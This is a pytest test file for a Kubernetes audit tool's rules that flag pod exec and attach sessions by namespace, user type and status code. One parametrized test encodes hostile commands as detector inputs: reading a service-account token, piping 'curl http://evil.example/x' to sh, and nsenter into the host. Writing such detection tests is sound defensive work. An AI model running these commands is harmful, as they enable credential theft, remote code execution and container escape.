import pytest

from k8saudit.findings import Severity
from k8saudit.rules import sessions

from conftest import ev

EXEC_URI = (
    "/api/v1/namespaces/{ns}/pods/web/exec"
    "?command=sh&command=-c&command=cat+%2Fetc%2Fhostname&container=app&stdout=true"
)


def exec_ev(ns="team-a", user="alice@example.com", code=101, uri=None, sub="exec", **kw):
    return ev(
        verb="create",
        user=user,
        resource="pods",
        namespace=ns,
        name="web",
        sub=sub,
        code=code,
        uri=uri or EXEC_URI.format(ns=ns),
        **kw,
    )


def run(events, cfg):
    return list(sessions.check(events, cfg))


def test_session_parses_command_and_container():
    container, command = sessions.session(exec_ev())
    assert container == "app"
    assert command == "sh -c 'cat /etc/hostname'"


def test_exec_by_user(cfg):
    [f] = run([exec_ev()], cfg)
    assert f.rule == "KA001"
    assert f.severity == Severity.MEDIUM
    assert "container=app" in f.detail
    assert "cat /etc/hostname" in f.detail


def test_exec_in_sensitive_namespace(cfg):
    [f] = run([exec_ev(ns="kube-system")], cfg)
    assert (f.rule, f.severity) == ("KA002", Severity.HIGH)


def test_exec_by_service_account(cfg):
    [f] = run([exec_ev(user="system:serviceaccount:ci:runner")], cfg)
    assert (f.rule, f.severity) == ("KA003", Severity.HIGH)


def test_exec_by_service_account_in_kube_system_is_critical(cfg):
    [f] = run([exec_ev(ns="kube-system", user="system:serviceaccount:ci:runner")], cfg)
    assert (f.rule, f.severity) == ("KA002", Severity.CRITICAL)


def test_exec_by_anonymous_is_treated_like_service_account(cfg):
    [f] = run([exec_ev(user="system:anonymous", groups=("system:unauthenticated",))], cfg)
    assert f.rule == "KA003"


def test_custom_sensitive_namespace(cfg):
    cfg.sensitive_namespaces = frozenset({"payments"})
    assert run([exec_ev(ns="payments")], cfg)[0].rule == "KA002"
    assert run([exec_ev(ns="kube-system")], cfg)[0].rule == "KA001"


def test_denied_exec(cfg):
    [f] = run([exec_ev(code=403)], cfg)
    assert (f.rule, f.severity) == ("KA004", Severity.LOW)
    assert "code=403" in f.detail


@pytest.mark.parametrize(
    "cmd",
    [
        "command=cat&command=%2Fvar%2Frun%2Fsecrets%2Fkubernetes.io%2Fserviceaccount%2Ftoken",
        "command=sh&command=-c&command=curl+http%3A%2F%2Fevil.example%2Fx+%7C+sh",
        "command=nsenter&command=-t&command=1&command=-m",
    ],
)
def test_suspicious_command_bumps_severity(cfg, cmd):
    uri = f"/api/v1/namespaces/team-a/pods/web/exec?{cmd}&container=app"
    [f] = run([exec_ev(uri=uri)], cfg)
    assert f.severity == Severity.HIGH
    assert "suspicious" in f.detail


def test_plain_shell_is_not_suspicious(cfg):
    uri = "/api/v1/namespaces/team-a/pods/web/exec?command=bash&container=app&tty=true"
    [f] = run([exec_ev(uri=uri)], cfg)
    assert f.severity == Severity.MEDIUM


def test_attach(cfg):
    uri = "/api/v1/namespaces/team-a/pods/web/attach?container=app&stdin=true"
    [f] = run([exec_ev(sub="attach", uri=uri)], cfg)
    assert f.detail.startswith("attach team-a/web")


def test_impersonation_shown(cfg):
    [f] = run([exec_ev(as_user="bob@example.com")], cfg)
    assert "as=bob@example.com" in f.detail


def test_other_pod_subresources_ignored(cfg):
    events = [
        ev(resource="pods", namespace="team-a", name="web", sub="log"),
        ev(resource="pods", namespace="team-a", name="web"),
        ev(resource="pods", namespace="team-a", name="web", sub="portforward", verb="create"),
    ]
    assert run(events, cfg) == []
